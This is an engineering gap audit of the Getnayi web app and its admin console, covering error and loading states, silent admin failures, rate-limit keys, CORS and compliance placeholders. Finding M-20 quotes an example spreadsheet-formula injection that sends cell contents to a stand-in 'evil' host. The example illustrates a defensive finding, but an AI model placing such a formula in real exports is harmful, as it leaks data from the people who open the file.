# Getnayi — Full Gap Audit (2026-11-29)

Read-only audit. No files changed except this report.

**Scope:** main app (79 routes, 112 API routes), admin app (58 pages), shared `src/lib`, `src/features`, service worker, design/system rules.
**Method:** route-state enumeration, static sweep of every `page.tsx`/`route.ts`, targeted reads of high-risk surfaces, and greps for state/a11y/error patterns.

---

## Scorecard

| Area | Grade | One-line reason |
|---|---|---|
| Route-level states (loading/error/not-found) | **D** | 1 `error.tsx` and 1 `not-found.tsx` for 79 routes; admin has **zero** of any |
| Network states (offline / slow / timeout / retry) | **B−** | Genuinely good offline + feed slow-network handling; doesn't generalise past the feed |
| Form submission resilience | **D** | Login, signup, forgot-password and reset-password `await` a server action with no `try/catch` — a rejected promise leaves the button spinning forever with no error |
| Success states | **D** | `SuccessState` exists and is imported by **0** files |
| Empty states | **C** | `EmptyState` exists and is imported by **0** files; ~5 pages hand-roll one |
| Error UX consistency | **C−** | `ErrorState` exists and is imported by **0** files; 18 files hand-roll copy |
| API robustness | **C** | Rate limiting is centrally complete and pagination is always capped, but 4 dashboard routes have no `try/catch`, limits key on IP not account, and the error envelope is used by 4 of 112 routes |
| Admin console | **C−** | Strong tables/confirm sheets, but silent failures + fake-success on session expiry |
| Accessibility | **C+** | Focus traps, keyboard rows, reduced-motion all present; no sort semantics and no skip link in admin |
| Design-system compliance | **C** | Locked tokens respected, but 10 routes violate the documented 960/720 width rule and 830 inline styles exist |

---

# BLOCKER

### BL-1. `/alerts` is a phantom route — every push notification with an `/alerts` destination 404s

The notification centre is **`/activity`** (`src/lib/navigation.ts:66` — `{ href: "/activity", icon: Bell }`). But `/alerts` is treated as a real destination everywhere except the filesystem:

- `src/app/(main)/alerts/` contains **only `loading.tsx`** — no `page.tsx`. The route renders a skeleton and then 404s.
- `src/lib/notifications/routes.ts:16` — `/alerts` is in `ALLOWED_ROUTE_PREFIXES`, so a push payload pointing at `/alerts` passes validation.
- `src/app/robots.ts:11` — `/alerts` is disallowed, cementing the assumption it exists.
- `src/lib/notifications/sw-routes.test.ts:104` — comment asserts *"The app's notification centre is /alerts. /notifications has no page."* This is factually wrong and the test enshrines it.
- `src/features/notifications/`, `src/components/notifications/`, `src/app/api/alerts/` are **empty directories**.

**Impact:** a user receives a push → taps → 404. The unread badge (`AppBadge` → `navigator.setAppBadge`) can show a count with no reachable inbox at that path.

**Fix:** either add `src/app/(main)/alerts/page.tsx` (re-export `/activity`) and keep the allowlist, or remove `/alerts` from `ALLOWED_ROUTE_PREFIXES` + `robots.ts`, delete the orphan `loading.tsx`, fix the test comment, and delete the three empty directories.

---

### BL-2. Admin: an expired session reports **success** for mutations that never ran

`apps/admin/src/proxy.ts:17` — `PUBLIC_PATHS = ["/login", "/auth/callback"]`. `/api/*` is not public, so an unauthenticated request is **307-redirected to `/login`**, which is a public **200 HTML** page.

Client handlers that only check `res.ok` therefore treat the redirect as success:

- `apps/admin/src/app/(panel)/categories/page.tsx:65-73` — `if (!res.ok)` is false → `onSuccess()` fires → `return true`. A save/delete/transfer is reported done.
- `apps/admin/src/app/(panel)/maintenance/page.tsx:150-160` — the optimistic toggle stays "on" for a write that never happened.
- `apps/admin/src/app/(panel)/videos/page.tsx:66-77` — `res.json()` throws `SyntaxError`, swallowed by `catch { console.error }`.

`adminGet` (`apps/admin/src/lib/admin-fetch.ts:10-24`) is the only helper that surfaces a status, and **no page branches on 401/403** or on the `SESSION_IDLE_TIMEOUT` / `MFA_REQUIRED` codes emitted at `apps/admin/src/lib/session.ts:255-263`. A repo-wide grep finds exactly **one** `401` check: `apps/admin/src/app/gate/unlock/page.tsx:42`.

**Impact:** a moderator whose idle timer expires mid-ban/publish gets a green "saved" and moves on. Worst possible failure mode for a moderation console.

**Fix:** have the proxy answer `/api/*` with `401 JSON` instead of redirecting; add a single `adminMutate()` helper that throws on `!res.ok || content-type !== json`; centralise a `401 → /login` redirect in it.

---

### BL-3. Admin: "All users" broadcast is one click, no confirmation, no recipient preview

- `apps/admin/src/app/(panel)/notifications/page.tsx:24,34` — `{ value: "all", label: "All users" }` is the **default** target.
- `:60-88` — `send()` POSTs immediately; no confirm step.
- `:178-179` — the button is gated only on `!title.trim()`.
- `apps/admin/src/app/api/notifications/route.ts:8` — `MAX_BROADCAST_RECIPIENTS = 100000`.

**Impact:** an irreversible mass push to the entire user base from a single misclick. Server-side `logAdminAction` records it after the fact; nothing can unsend it.

**Fix:** require a typed confirmation ("SEND TO ALL"), show the resolved recipient count from the pending send, and default the selector to a specific audience.

---

### BL-4. A dropped connection turns the login and signup buttons into permanent spinners

Four auth forms follow the same pattern — set the loading flag, `await` the server action, clear the flag — with **no `try/catch` and no `finally`**. If the action *rejects* rather than returning `{error}`, the clear never runs:

| File | Lines | Consequence |
|---|---|---|
| `(auth)/login/parts/LoginForm.tsx` | `88-94` | "Signing in…" forever, no error, no retry |
| `(auth)/signup/parts/CreateAccount.tsx` | `143-155` | "Create account" disabled forever on the acquisition funnel |
| `(auth)/forgot-password/page.tsx` | `66-70` | reset mail never confirmed sent or failed |
| `(auth)/reset-password/page.tsx` | `85-89` | password form dead after the email link |

A rejected server action is the normal shape of: a 502 during a Vercel deploy, an offline-to-online transition mid-submit, a mobile network drop, and any thrown body-parsing error. The Google sign-up path in the same file *does* use `try/finally` (`CreateAccount.tsx:190-202`), so the safe pattern was known and not applied to email.

`AppBoot` does not rescue any of this — it is cold-start-only and returns early for guests and flow-guarded pages (`src/components/flow/AppBoot.tsx:72-84`).

**Impact:** the two screens that decide whether a user can enter the product can become permanently unresponsive with no message. This is the most damaging single defect in the audit and the cheapest to fix.

**Fix:** wrap each in `try { … } catch { setErrors({form: "Network error — check your connection and try again"}) } finally { setLoading(false) }`.

---

### BL-5. The statutory Grievance Policy ships literal counsel placeholders and has no inbound link

`src/app/legal/grievance-policy/page.tsx` is a real, statically routed, indexable page with metadata describing it as *"Getnayi grievance redressal policy under India's IT (Intermediary Guidelines) Rules, 2021 and the DPDP Act, 2023."* Two required fields are unfilled:

- `:39` — `Name` → `[Name — to be finalised by legal counsel]`
- `:47` — `Address` → `[Registered office address, India — to be finalised by legal counsel]`

The officer's **name and registered address are the two facts the IT Rules grievance mechanism requires to be published**. Everything else on the page (designation, `privacy@getnayi.com`, ack/resolution SLAs) is filled in, which makes the omission look like an oversight rather than a draft.

Compounding it: the page is **not linked from anywhere**. `/legal` builds its index from `legal_documents` in the DB (`src/lib/legal.ts:…listPublishedLegalDocuments`), and `grep` finds zero references to `/legal/grievance` outside the file itself; `src/app/sitemap.ts` does not list it either. So the compliance artefact exists but no user, crawler or reviewer can reach it.

**Impact:** launch/compliance blocker for the Indian market, not a rendering bug. Either the page must not be public until it is accurate, or it must be accurate.

**Fix:** populate both fields from one source (`AppSetting`/CMS), add the route to the legal index explicitly, and fail closed (404) if the values are unset rather than publishing bracketed placeholders.

---

# HIGH

### H-1. One error boundary for 79 routes — every render throw nukes the whole page

- `src/app/error.tsx` is the **only** `error.tsx` in the app.
- No `src/app/global-error.tsx` exists.

Any throw in a nested segment bubbles to the root boundary, replacing the feed chrome, the sidebar, breadcrumbs and any in-progress state with the generic 500 screen. A layout-level throw has **no** boundary at all and falls through to Next's unstyled default error page.

**Fix:** add `global-error.tsx`; add `error.tsx` at least for `(main)/video`, `(main)/settings`, `(main)/upload`, `(main)/profile` so recovery is contextual.

---

### H-2. 8 dynamic routes return HTTP 200 for missing entities

`notFound()` is called in only 6 pages: `activity/[id]`, `best/[slug]`, `brand/[id]`, `deals/[id]`, `product/[id]`, `legal/[slug]`.

**Missing `notFound()` (verified, all return 200):**

| Route | Effect |
|---|---|
| `video/[id]` | deleted video renders an empty shell at 200 |
| `u/[username]` | unknown user renders a profile shell at 200 |
| `creator/[id]` | same |
| `category/[id]` | same |
| `h/[tag]` | same |
| `video/[id]/comments` | empty comments page at 200 |
| `settings/media/[id]/analytics` | empty analytics at 200 |
| `brand/deals/[id]/analytics` | empty analytics at 200 |

**Impact:** wrong HTTP semantics for crawlers/caches, soft-404s that look like working pages, and no 404 UI for the user.

---

### H-3. 28 of 79 routes render with no loading state

30 `loading.tsx` files exist, and Next inherits them into child segments, so **51 of 79** routes are covered. The remaining **28** are not:

```
(auth)/login, (auth)/signup, (auth)/forgot-password, (auth)/reset-password,
(auth)/onboarding, (auth)/delete-account, (auth)/account/pending, (auth)/account/reactivate
(main)/apply, (main)/best/[slug], (main)/brand/dashboard, (main)/brand/manage,
(main)/brand/deals/[id]/analytics, (main)/product/[id], (main)/studio
auth/profile-setup, auth/verified, auth/verify-email
legal/{index,cookies,grievance-policy,guidelines,terms}, legal/[slug]
maintenance, offline, / (root)
```

Two groups matter most: the **auth funnel** (nothing renders while the session/plan check runs — the first screen a new user sees) and the **brand/creator dashboards** (`/brand/dashboard`, `/brand/manage`, `/studio`, per-deal analytics), which are the slowest queries in the app and the ones a paying customer opens most often.

On a cold Supabase query the user sees a blank frame until the server responds. `LoadingState` is already the standard; this is the cheapest perceived-quality fix in the list.

---

### H-4. Three of the four shared state primitives are dead code

| Component | Imported by |
|---|---|
| `LoadingState` | **22 files** ✅ |
| `ErrorState` | **0 files** ❌ |
| `EmptyState` | **0 files** ❌ |
| `SuccessState` | **0 files** ❌ |

`ErrorState` already supports `RATE_LIMITED` + `retryAfterSeconds` — built, tested, never used.

Consequence: at least 18 files hand-roll error copy (`"Something went wrong"`, `"Failed to load"`, `"Could not load"`, `"Unable to load"`) with no shared retry, tone, or a11y. Heaviest: `features/settings/CreatorApplication.tsx` (6), `(main)/saved/SavedClient.tsx` (4), `settings/billing/EliteStrip.tsx` (2), `creator/workspace/VideosTab.tsx` (2).

**Fix:** adopt `ErrorState`/`EmptyState` where hand-rolled copy exists, or delete them. Dead primitives are a maintenance liability that reads as "already solved".

---

### H-5. 40 of 43 client files that call `/api/*` have no cancellation

`AbortController`/`AbortSignal` appears in only 3 of the 43 TSX files that `fetch('/api/...')`. Uncovered high-traffic screens include `activity`, `saved`, `brand/dashboard`, `creator/workspace/*`, `settings/*`, `profile/edit`, `suggestions`, and `FollowListPage`.

**Impact:** fast tab/route switching lets a stale response overwrite fresh state; unmounted components still `setState`; a slow request cannot be superseded. `search` and `feed` do this correctly — the pattern exists and simply isn't applied.

---

### H-6. Admin: no route states at all (0 of 58 pages)

`apps/admin/src/app` contains **zero** `loading.tsx`, `error.tsx`, `not-found.tsx`, `global-error.tsx`, `template.tsx`. `(panel)/layout.tsx:8-42` wraps `children` with no boundary.

Any render throw → Next's default error screen with no re-auth path and no "back to dashboard". SPA navigation shows no loading affordance. Detail routes are soft 404s (200 + "not found" text): `videos/[id]:224`, `pilots/[id]:121`, `legal/[id]:210`.

---

### H-7. Admin: silent data-load failures — an empty table reads as "nothing to moderate"

The dominant pattern is `catch (err) { console.error(err) }` with no user-visible state, and `setLoading(false)` in `finally` **without** re-setting `loading = true` on refetch:

- `(panel)/users/page.tsx:64-75` — failed refetch leaves **stale rows** with no indicator
- `(panel)/videos/page.tsx:66-77`, `(panel)/uploads/page.tsx:70-81`
- `(panel)/moderation/page.tsx:110-136` — `res.ok ? res.json() : null` discards 401/500
- `(panel)/analytics/page.tsx:27-31`, `(panel)/promotions/page.tsx:36-50`
- `(panel)/profile/page.tsx:28-37` — `.then(r => r.json())` with no `ok` check → blank form

Only `deals` (`:340-347`, error + Retry) and `dashboard` (`:31-47`, "Try again") model this correctly. `reports` (`:279-293`) and `applications` (`:80-99`) show an error string but ship **no Retry control**.

---

### H-8. Admin: three irreversible actions with no confirmation

| Action | File:line | Why it matters |
|---|---|---|
| Toggle site-wide Maintenance Mode **on** | `(panel)/maintenance/page.tsx:137-173` | 503s the entire public app instantly, no interstitial |
| Bulk `Remove` on videos | `(panel)/videos/page.tsx:151-188, 328-351` | single-row remove *does* confirm (`:407-418`) — the asymmetry is the bug |
| Archive/Expire deal | `(panel)/deals/page.tsx:310-321` | runs straight from the row action list |

---

### H-9. Admin moderation queue lacks bulk / claim / undo / shortcuts

- **No bulk actions** on `/moderation`. Selection exists on `comments:329`, `deals:418`, `videos:379` — not on the queue.
- **No assignment/claim** — items are not owned, so two moderators can action the same report.
- **No undo** after Approve/Reject/Remove.
- **Approve does not confirm** (`moderation/page.tsx:205-235`) while Remove (`:179-203`) and Dismiss (`:237-261`) do.
- **No keyboard review** in the queue — the A/R/X/J/K workflow exists only on the video detail page (`videos/[id]/page.tsx:335-375`).

---

### H-10. 10 routes break the documented 960/720 width rule

AGENTS.md: *"Browse pages: TWO universal measures only — 960px wide and 720px narrow… Do NOT re-introduce 1120px or 5-col grids."*

| Width | File |
|---|---|
| 1440 | `(main)/brand/application/page.tsx:73` |
| 1440 | `features/settings/CreatorJourney.tsx:234` |
| 1280 | `(main)/product/[id]/page.tsx:42` |
| 1280 | `(main)/search/results/page.tsx:7` |
| 1280 | `(main)/trending/page.tsx:48` |
| 1280 | `(main)/video/[id]/page.tsx:113` |
| 1080 | `(main)/brand/[id]/page.tsx:50` |
| 1080 | `(main)/creator/[id]/page.tsx:40` |
| 1080 | `(main)/saved/page.tsx:39` |
| 1080 | `(main)/creator/workspace/StudioShell.tsx:108` |

**Impact:** the app reads as several different apps depending on which page you land on — the exact "giant cards" failure the rule was written to prevent.

---

### H-11. Four creator/brand analytics routes have no `try/catch` — a DB blip returns a non-JSON 500

Each of these handles the **RPC error object** but wraps nothing in `try`, so any rejected await (`supabase.auth.getUser()`, cookie refresh, the PostgREST call itself) throws out of the handler:

| Route | Lines | `try` blocks |
|---|---|---|
| `api/brand/deals-analytics/route.ts` | 42 | 0 |
| `api/brand/deals/[id]/analytics/route.ts` | 58 | 0 |
| `api/creator/analytics/route.ts` | 59 | 0 |
| `api/creator/videos/[id]/analytics/route.ts` | 78 | 0 |

Example of the hole — `deals-analytics/route.ts:20,29`:

```ts
const { data: profile } = await supabase.from("User")... // unguarded
const { data, error } = await supabase.rpc("brand_deal_stats", {...});
if (error) { ... return 500 }   // handles error objects only
```

**Impact:** on a transient failure the client receives Next's default `500 Internal Server Error` **text**, not `{error:{code,message}}`. The dashboard's JSON parse fails and the whole analytics panel dies instead of showing a retry — and the failure is logged by Next rather than under the route tag. 37 of 112 handlers have no `try` at all, but these four are the ones a paying brand or creator hits daily.

**Fix direction:** the canonical pattern already exists — `api/users/[id]/route.ts:38-41` wraps the body and falls through to `apiErrorMessage`.

---

### H-12. No skip link in the admin panel

`src/app/layout.tsx:226` has a skip link in the main app; `apps/admin/src/app/(panel)/layout.tsx:12-41` renders a sidebar + header before `<main>` with **no** skip link (grep for "Skip to" → 0 hits). Keyboard users must tab through the entire nav on every page.

---

### H-13. Outages are rendered as "this account is gone" on every public entity page

H-2 is about a *missing row*. This is the mirror bug: an **error** is rendered with the not-found UI. Both tell the visitor and the crawler the same false thing.

| Route | Code | What the visitor sees |
|---|---|---|
| `(main)/u/[username]/page.tsx:11-14` | destructures `{ data }` and **discards `error`** | "User not found" card, HTTP 200 |
| `(main)/creator/[id]/page.tsx:24-27` | logs `creatorError`, renders `creator={null}` | not-found card, HTTP 200 |
| `(main)/brand/[id]/page.tsx:33-36` | same for `brandError` | not-found card, HTTP 200 |
| `(main)/product/[id]/page.tsx:39-40` | `loadProduct(id).catch(() => null)` then `notFound()` | **hard 404** for a live product |
| `(main)/best/[slug]/page.tsx:90-96` | `if (!error && data)` — error silently skipped | empty "best under ₹X" SEO page at 200 |

**Impact:** a 30-second Supabase blip tells every profile visitor the account was deleted, de-indexes live product URLs (H4's flavour is the worst: `notFound()` emits a real 404, which search engines treat as authoritative), and publishes empty landing pages. The correct behaviour already exists next door — `VideoPlayerPageClient.tsx:36-62` distinguishes "no row" from "request failed" and offers retry.

**Fix:** on `error`, render a retryable error card; call `notFound()` only for a confirmed empty result. For `product/[id]`, never map a caught exception to `notFound()`.

---

### H-14. Three routes render a blank frame while streaming — `Suspense` with no fallback

| Route | Code | Result |
|---|---|---|
| `(auth)/signup/SignupClient.tsx:9` | `<Suspense>` — **no `fallback` prop at all** | React's default fallback is `null`: an empty white document until the client chunk hydrates |
| `(auth)/reset-password/page.tsx:215` | `<Suspense fallback={null}>` | blank frame over the entire password form, on a link opened from email |
| `(main)/hashtags/page.tsx:31` | `<Suspense fallback={null}>` | blank frame on a browse page that already has `LoadingState` |

`/login` gets this right — `LoginClient.tsx:11` passes `<LoginFallback />`. So the acquisition funnel shows a branded skeleton on login and nothing at all on signup.

**Impact:** on a slow connection the signup page is indistinguishable from a broken/blank page; combined with BL-4 this is the worst-performing path in the product.

**Fix:** pass the existing `LoginFallback` to signup and `LoadingState` to the other two.

---

# MEDIUM

### M-1. Rate limits key on IP, not on the account — and one route has a single global bucket

Coverage itself is **not** a gap: `src/lib/rate-limit-registry.ts` classifies all **112** main-app routes (182 patterns, 0 unmatched), and `src/middleware.ts:605-611,723-749` enforces the resolved policy on `/api/:path*`. `npm run verify:rate-limits` fails the build on a new unclassified route. The problem is *what the key is*.

Authenticated routes bucket on `ipKey(request)` only:

```
notifications GET (30/min), notifications PATCH (20/min)
me/privacy, blocks GET+POST, me/creator-status
legal/{accept,notice,history,consent}
users/[id], users/[id]/liked, products/[id]
```

**Both directions are wrong:** a school/office/carrier NAT shares one budget, so legitimate users 429 each other (notifications polls at 30/min); and one account rotating IPs has no account-level ceiling at all — only `comments`, `like`/`save`, `upload` and `reports` add a user bucket.

Worse, one route is genuinely global — `api/push/quiet-hours/route.ts:7-10` ignores the request entirely:

```ts
export async function GET() {                       // no request arg
  const ip = ipKey(new NextRequest("http://local")); // constant
  const rl = await rateLimit({ key: `quiet-hours-get:${ip}`, limit: 30, windowMs: 60_000 });
```

Every user in every region shares that 30/min counter; a single client polling every 2s 429s the endpoint for everyone. The session is read on the next line, so the identity was available.

Related: `api/auth/linked-accounts/route.ts:50-54` computes a `5/hour` **user** bucket alongside the IP bucket and then only checks `ipLimit.ok` — the account limit is paid for and discarded (same at `:83-87` for DELETE).

### M-2. Validation is manual everywhere; zero routes use a schema library

`zod` is imported by **0 of 112** routes. 15 mutating routes have no recognisable validation at all:

```
billing/cancel, blocks/[id], brand/profile, csp-report, deals/[id]/tap,
legal/acknowledge, me/clear-watch-history, me/delete, metrics,
products/[id]/questions, push/preferences, push/unsubscribe,
videos/[id]/like, videos/[id]/save, videos/[id]/share
```

Six of those are trivially safe (booleans, no body). The rest accept free-form input.

### M-3. Five server-side `fetch` calls have no timeout

`src/lib/flow/client-role.ts`, `src/lib/batch-events.ts`, `src/lib/external-link.ts`, `src/lib/push.ts` (3 calls), `src/lib/vitals.ts`.

`lib/push.ts` is the concerning one — it runs inside the notification fan-out; a hung FCM request can stall the route.

### M-4. `src/lib/retry.ts` is dead code

Imported by **0** files. `circuit-breaker` is imported by 3 files outside its own test. Meanwhile 108 `await fetch(` sites exist with only 27 using `AbortSignal.timeout`. Either wire retry in or delete it.

### M-5. One route leaks a raw upstream error to the client

`src/app/api/auth/change-email/route.ts:79` returns `error.message` verbatim — the only route of the 112 that does:

```ts
return NextResponse.json({ error: error.message ?? "Could not update email. Try again." }, { status: 400 });
```

That surfaces Supabase/GoTrue internals (rate-limit text, SMTP failures, "user already registered", project refs) to an authenticated caller. Every other route returns a fixed string — `apiErrorMessage(error, "Could not update email. Try again.")` already exists for exactly this.

### M-6. 7 client files mutate the server with no user feedback at all

No toast, no `aria-live`, no `role="alert"`:

```
(main)/activity/[id]/ActivityDetailClient.tsx
(main)/deals/[id]/DealDetailClient.tsx
settings/notifications/.../QuietHours.tsx
settings/notifications/.../index.tsx
components/landing/ReferralCapture.tsx
features/profile/FollowListPage.tsx
providers/consent-provider.tsx
```

`FollowListPage` is the notable one — follow/unfollow with no confirmation either way.

### M-7. Admin: pagination is wrong on 4 pages

`rows.length < 50` is used to disable "Next", which is incorrect on an exact-multiple boundary and with server-side filtering:

`creators:155`, `brands:152`, `catalog:186`, `intent:236`

Also `deals/page.tsx:95` hard-caps at `limit=100` with no pager, and `api/promotions/route.ts:26` caps at `.limit(200)` with no pager.

### M-8. Admin: two competing confirmation dialects

`window.confirm` / `window.prompt` in `content/page.tsx` (publish, delete, rollback, at `:393-424, 437-455, 519, 555`) and `security/rate-limits/page.tsx:197-220`. Everything else uses the styled `Sheet`. `window.prompt("what changed?")` for an audit summary can be cancelled into `""` silently (`content:397`).

### M-9. Admin: no skeletons, no streaming, no optimistic primitives

No `Skeleton` component, zero `Suspense`, zero `useTransition`, zero `useOptimistic`. Loading is a centred paragraph on 13+ pages (`users:354`, `moderation:400`, `deals:376`, `comments:293`, `applications:278`, `creators:144`, `brands:141`, `catalog:168`, `intent:216`, `pilots:116`, `legal:146`, `push-health:172`, `waitlist:142`).

### M-10. Admin: unbounded aggregate loads

- `content/page.tsx:311-326` → `limit=2000` (entire CMS) on every load
- `api/ops/subscriptions/route.ts:15` → `select("plan, planStatus").limit(20000)` (all users) aggregated in app code
- `api/legal/route.ts:36,44` → `.limit(500)` / `.limit(1000)`
- `api/cms/media/route.ts:14` → `.limit(500)`
- `api/pilots/route.ts:21` → `.limit(1000)`
- `api/creators/route.ts:26` → `.limit(500)` per search

No N+1 — joins use `Map` correctly (`catalog:47-48`). This is purely unbounded page weight.

### M-11. Admin `DataTable` has no sorting and no `aria-sort`

`DataTable.tsx:98-110` renders plain `<th>`; the `Column` type (`:6-12`) has no sort key. Sorting exists only server-side on `/reports` (`reports:57-74`). A table of 200 users cannot be sorted by column.

### M-12. Admin: no tablet nav, tables overflow with fixed widths

Sidebar collapses below `lg` (1024px) into a drawer (`AdminSidebar.tsx:221,227`); header reserves `pl-12` (`layout.tsx:17`). There is **no** 768–1023 persistent nav, unlike the main app's documented system. Tables rely on `overflow-x-auto` with **fixed pixel column widths** (`deals:278-307` → 130/140/90/120) and `min-w-[640px]` applied **only** when `virtual` (`DataTable.tsx:76`). At 375px the primary action column can sit off-screen with no sticky column.

### M-13. 830 inline styles and raw hex in 7 files

`style={{` appears **830** times. Raw hex survives in `pricing/page.tsx`, `layout.tsx`, `SplashScreen.tsx`, `HashtagText.tsx`, `AuthShared.tsx`, `Badge.test.tsx`, `CouponCopy.tsx`. Design tokens exist (`src/design-system/`) and are bypassed.

### M-14. Metadata coverage is thin — 29 of 79 routes

`generateMetadata` in 8 routes, `export const metadata` in 21. The other 50 inherit the root title/description. Given the SEO work already done (`sitemap.ts`, `robots.ts`), this is the leftover half.

### M-15. Slow-network handling stops at the feed

`useNetworkQuality` (reads `saveData`, `effectiveType`, `downlink`) is consumed by **2** components, both in `feednext` (`VideoSurface`, `FeedSnap`). `navigator.onLine` appears in 4 files (`OfflineIndicator`, `ColdStartWarm`, `PolicyUpdateManager`, `UploadNext`). Every other route behaves identically on 2G and gigabit — no reduced-image mode, no deferred fetch, no "slow connection" hint.

### M-16. Feed is well covered; the rest of the app is not

For reference, what "good" looks like here (`FeedNextClient/index.tsx:198-237`):

```
error → <FeedErrorState onRetry={retry}>
loading → <FeedLoadingState poster={…}>
empty → <FeedEmptyState tab canUpload>
end → <section aria-label="End of feed">
more → <div aria-live="polite" aria-label="Loading more videos">
```

That's five distinct states on one surface — and that pattern exists nowhere else.

### M-17. `CORS_ALLOWED_ORIGINS` is inert for browser clients

The middleware documents the intent (`src/middleware.ts:120-127`) and then short-circuits before the allowlist is ever consulted:

```ts
// :129-130
const site = request.headers.get("sec-fetch-site");
if (site === "cross-site") return false;   // ← browsers send this on preflight
// :136
const allowlist = process.env.CORS_ALLOWED_ORIGINS?.split(",")...;
```

Browsers send `Sec-Fetch-Site: cross-site` on CORS preflights, so an allowlisted origin is rejected at `:130`. And even when `allowedOrigin()` passes, `OPTIONS` (`:592-599`) returns a bare `NextResponse.next()` or a 403 with **no `Access-Control-Allow-*` headers** — there are zero `Access-Control` occurrences in the whole middleware file (verified: 0 matches). A preflight can never succeed.

**Impact:** the documented integration path fails closed. Security is intact (that's why this is Medium, not Blocker), but any dashboard/partner origin configured in `CORS_ALLOWED_ORIGINS` simply cannot call `/api/*`.

**Fix direction:** exempt `OPTIONS` from the `sec-fetch-site` short-circuit, and emit `Access-Control-Allow-Origin/Methods/Headers` + `Vary: Origin` only for allowlisted origins.

### M-18. The error envelope exists and is used by 4 of 112 routes

`src/lib/api-error.ts` and `src/lib/http.ts:35-40` define `{error:{code,message,requestId}}` with `apiError()` and `requestId()`. Measured usage:

- `apiError(` — **4** routes (`videos`, `videos/create-upload`, `videos/[id]/comments`, `videos/[id]/comments/[commentId]`)
- `requestId(` — **2** routes (`legal/accept`, `legal/notice`)
- `NextResponse.json({ error: "…" })` — **321** sites
- ad-hoc `{error:{code,message}}` — `blocks:49,61`, `me/creator-status:29`

**Impact:** the client cannot write one error handler, and support cannot correlate a user report to a request id on 108 of 112 routes. This is the root cause of the 18 hand-rolled error strings in H-4.

### M-19. Three endpoints convert bad input or an outage into a misleading status

| Route | Bug | Result |
|---|---|---|
| `api/hashtags/videos/route.ts:29` | `new Date(cursor).toISOString()` throws `RangeError` for any stale/corrupt cursor; the catch-all at `:42-43` returns `{error:"Request timed out."}` with **504** | Nothing timed out. Clients see a gateway error, and 504s pollute latency monitoring. |
| `api/username/availability/route.ts:93-95,104-106` | RPC failure and unexpected errors both return **200** with `available:false` | A DB blip tells every signup that their chosen handle is taken. No 500 path exists, so monitoring never sees it. |
| `api/reports/route.ts:106-110`, `api/notifications/route.ts:24-26` | cursor split on `"|"` and fed straight into a timestamp filter, never validated | Malformed cursor → PostgREST 4xx → reported as a generic 500. `users/[id]/liked/route.ts:30-32` shows the correct validation. |

### M-20. Creator analytics CSV is vulnerable to spreadsheet formula injection

`src/lib/analytics/csv.ts:3-6` quotes only for `"`, `,` and `\n` — it never neutralises a leading `=`, `+`, `-` or `@`. Line `:66-68` writes the **user-controlled video title** into the first column, so a title of `=HYPERLINK("https://evil/?d="&A1,"click")` executes when the creator opens their own export in Excel or Sheets.

Blast radius is self-only (a creator downloads their own data), hence Medium not High — but it is a free primitive if a title can be set by another party.

### M-21. Five pages throw straight to the root 500 where the app already has a retry pattern

| Route | Code | Notes |
|---|---|---|
| `/categories` | `page.tsx:35` `if (error) throw error` | inside `cachedJson`, so the throw propagates through the cache wrapper too |
| `/category/[id]` | `page.tsx:34` same | |
| `/activity/[id]` | `page.tsx:29` same | this is the page a push tap opens; the id is still valid on retry |
| `/legal` | `lib/legal.ts:202` `throw error` | compliance/ads-review surface, no `legal/error.tsx`, no `legal/loading.tsx` |
| `/legal/[slug]` | `lib/legal.ts:229` same | a published policy becomes an unstyled 500 |

All five lose the app chrome (H-1) and offer no retry. `/discover` and `/trending` already do this correctly — catch, set `loadError`, render an error card with retry (`discover/page.tsx:40-46`).

### M-22. Two auth gates on the same route, only one of which preserves the return path

`(main)/settings/layout.tsx` guards with `requireAuthOrRedirect()` (keeps `?redirect=`) **and** `(main)/settings/page.tsx:22` independently calls a bare `redirect("/login")`. Layouts and pages render concurrently, so the page-level redirect can win and silently drop the destination — the user signs in and lands on the feed instead of settings.

Brand routes have the opposite problem: no `brand/layout.tsx` gate at all, and every page redirects to bare `/login` (`brand/dashboard/page.tsx:10-12`, `brand/manage`, per-deal analytics). `/creator/workspace` shows the intended shape (`workspace/layout.tsx` gate + return param).

**Fix:** delete the page-level redirect where a layout already guards, and add one guarded `brand/layout.tsx` using `requireAuthOrRedirect`.

### M-23. `/help` makes eight sequential CMS round-trips before first byte

`(main)/help/page.tsx:72-85` awaits `getContent(...)` one key at a time — eight sequential cached RPCs, because different key arrays cannot share a cache entry — then awaits a parallel FAQ batch. Each read is bounded at 3 s (`lib/content.ts:26-35`), so a degraded DB can add ~24 s of serial latency before the skeleton is even considered, on the page users open *when something is wrong*.

`getContentEntries([...])` already exists and takes the whole key list in one call.

---

# LOW

- **L-1.** 62 `console.error` sites in the admin app with no client telemetry; client render/fetch failures never reach `security_log`.
- **L-2.** Admin detail routes are soft 404s (200 + text) — mitigated by the app being `noindex`, so impact is display only.
- **L-3.** No `template.tsx` in either app — page-local state is not reset on related-route navigation.
- **L-4.** Admin `PageHeader` has no breadcrumb/back affordance (`PageHeader.tsx:7-16`); detail pages hand-roll "Back to …".
- **L-5.** Broadcast page shows a "Total audience" `StatCard` derived from **past** sends (`notifications:197`), not the size of the pending send.
- **L-6.** Scheduled-window cancel in maintenance has no confirm (`maintenance:201-203`).
- **L-7.** `deals` Archive/Expire have no confirm (`deals:310-321`) — reversible, but inconsistent.
- **L-8.** Three empty directories (`src/features/notifications`, `src/components/notifications`, `src/app/api/alerts`) — leftovers that mislead readers about what exists.
- **L-9.** `prefers-reduced-motion` in 16 CSS files, `focus-visible` in 22 — present but not universal.
- **L-10.** MFA recovery mode still gates submit on the 6-digit OTP length. `MfaChallengeClient.tsx:249` is `disabled={pending || code.length < OTP_LENGTH}` with `OTP_LENGTH = 6`, but recovery codes are 10 random bytes → ~14 base64url chars (`apps/admin/src/lib/recovery-codes.ts:10-17`). Submit enables on a 6-char prefix and returns "invalid code" on a correct full code that hasn't been fully typed yet.
- **L-11.** `getMaintenanceMessage()` (`src/lib/maintenance-message.ts:16-29`) is `try/catch`-guarded but has **no deadline**. A hanging admin query delays `/maintenance` — the one page that must always render — for as long as the driver allows. `lib/content.ts` already shows the `Promise.race` pattern.
- **L-12.** `/activity` and `/activity/[id]` disagree on the guest contract: the list renders a "See what's happening / Sign in" card (`ActivityClient.tsx:192-200`), the detail redirects to `/login?redirect=…` (`activity/[id]/page.tsx:26`). Same feature, two behaviours.

---

# What is already strong (do not rebuild)

Worth stating explicitly so effort isn't wasted:

| Surface | Why it's good |
|---|---|
| **Offline** | `OfflineIndicator`, `/offline` page with `OnlineRetry`, SW `CACHE_VERSION v13` with shell/static/image/api caches and a same-origin allowlist. `/offline` copy is honest ("anything you tried offline will need to be retried"). |
